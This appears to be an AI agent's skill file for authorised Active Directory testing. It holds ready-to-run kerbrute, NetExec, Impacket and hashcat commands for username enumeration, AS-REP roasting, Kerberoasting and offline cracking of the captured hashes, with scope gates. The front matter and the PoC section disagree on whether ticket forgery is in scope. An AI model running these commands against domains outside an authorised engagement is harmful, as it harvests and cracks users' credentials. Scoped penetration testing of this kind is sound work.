---
name: ad-kerberos
description: "Kerberos abuse testing: username enumeration, AS-REP roasting, Kerberoasting, and ticket capture for offline analysis. Captures are the PoC; cracking and ticket forgery are in scope. Triggers: 'kerberos', 'kerberoast', 'as-rep roast', 'asreproast', 'getnpusers', 'getuserspns', 'kerbrute', 'golden ticket', 'silver ticket', 'spn', 'ad-kerberos'."
attack: [T1558.003, T1558.004]
cwe: [CWE-522]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# Kerberos Attacks

Roasting attacks are offline by nature: the DC hands out encrypted material,
and the work happens locally. The capture is the finding; cracking is offline
work; using a cracked credential is in scope.

## Preconditions

- Engagement initialized; DC in `scope.txt`
- `engagement-conventions` read
- Valid usernames (from `ad-recon-enum`) or a username wordlist
- `kratos-tools` sandbox up

## Phases

### Phase 1 — Username enumeration

```bash
# host level: one PowerShell-safe line
docker exec kratos-tools bash -lc 'kerbrute userenum -d DOMAIN.LOCAL --dc DC-IP /opt/wordlists/usernames-shortlist.txt -o /workspace/logs/ad-kerberos/users.txt'
```

Kerberos replies distinguish valid accounts (pre-auth required) from invalid
ones. This is safe at low rates; pace per intensity.

### Phase 2 — AS-REP roasting

Accounts without pre-authentication return an AS-REP encrypted with their
password hash:

```bash
docker exec kratos-tools bash -lc 'nxc ldap DC-IP -u /workspace/logs/ad-kerberos/users.txt -p "" --asreproast /workspace/logs/ad-kerberos/asrep.txt 2>&1 | tee /workspace/logs/ad-kerberos/asrep-run.txt'
```

Impacket alternative:

```bash
docker exec kratos-tools bash -lc 'GetNPUsers.py DOMAIN.LOCAL/ -dc-ip DC-IP -usersfile /workspace/logs/ad-kerberos/users.txt -format hashcat -outputfile /workspace/logs/ad-kerberos/asrep-impacket.txt 2>&1 | tee /workspace/logs/ad-kerberos/asrep-impacket-run.txt'
```

### Phase 3 — Kerberoasting

Accounts with SPNs yield service-ticket material crackable offline:

```bash
docker exec kratos-tools bash -lc 'nxc ldap DC-IP -u USER -p PASS -d DOMAIN.LOCAL --kerberoasting /workspace/logs/ad-kerberos/kerberoast.txt 2>&1 | tee /workspace/logs/ad-kerberos/kerberoast-run.txt'
```

Impacket alternative:

```bash
docker exec kratos-tools bash -lc 'GetUserSPNs.py DOMAIN.LOCAL/USER:PASS -dc-ip DC-IP -request -outputfile /workspace/logs/ad-kerberos/kerberoast-impacket.txt 2>&1 | tee /workspace/logs/ad-kerberos/kerberoast-impacket-run.txt'
```

### Phase 4 — Offline cracking (bounded)

```bash
docker exec kratos-tools bash -lc 'hashcat -m 18200 /workspace/logs/ad-kerberos/asrep.txt /opt/wordlists/passwords-500.txt --force -o /workspace/logs/ad-kerberos/cracked-asrep.txt'
docker exec kratos-tools bash -lc 'hashcat -m 13100 /workspace/logs/ad-kerberos/kerberoast.txt /opt/wordlists/passwords-500.txt --force -o /workspace/logs/ad-kerberos/cracked-kerb.txt'
```

CPU baseline: small lists only. Document expected crack time if using larger
lists. Cracked credentials are used only after the gate.

## Expected output

- Valid username list
- AS-REP and/or Kerberoast captures (hash files, gitignored)
- Cracked credentials where trivial (reported by account, not plaintext)

## Evidence

`evidence/ad-kerberos-<domain>/`: user list, capture counts, sample redacted
hashes, and a README with the attack path. Hash files stay in `logs/`.

## PoC

**Capture proof only:**

- A captured AS-REP or service ticket (redacted sample in the report)
- No ticket forgery, no golden/silver tickets, no credential use before the gate

Marker first: prove it, record it, continue as the finding and scope require.

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| Using cracked credentials for access | `ad-netexec` | in scope + blast radius noted |
| Golden/silver ticket forgery | `ad-privesc-lateral` | in scope + blast radius noted + krbtgt material |
| Kerberoasting at scale across trusts | `report-generation` as finding | in scope + blast radius noted |

## Next phase

- → `ad-netexec` to validate cracked credentials
- → `ad-privesc-lateral` with ticket paths
- → `report-generation`

## Definition of done

- [ ] Username enumeration and roast captures recorded with hash/AS-REP evidence; cracking outcome recorded or marked unchanged.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- Roasting depends on SPN/no-preauth misconfigurations; cracking is offline and time-bound; cracked creds need the continuation condition.

## References

- Impacket: https://github.com/fortra/impacket
- NetExec: https://www.netexec.wiki/
- hashcat example hashes: https://hashcat.net/wiki/doku.php?id=example_hashes
- red-book Active Directory (further reading, not copied): https://red.infiltr8.io/redbook/ad/
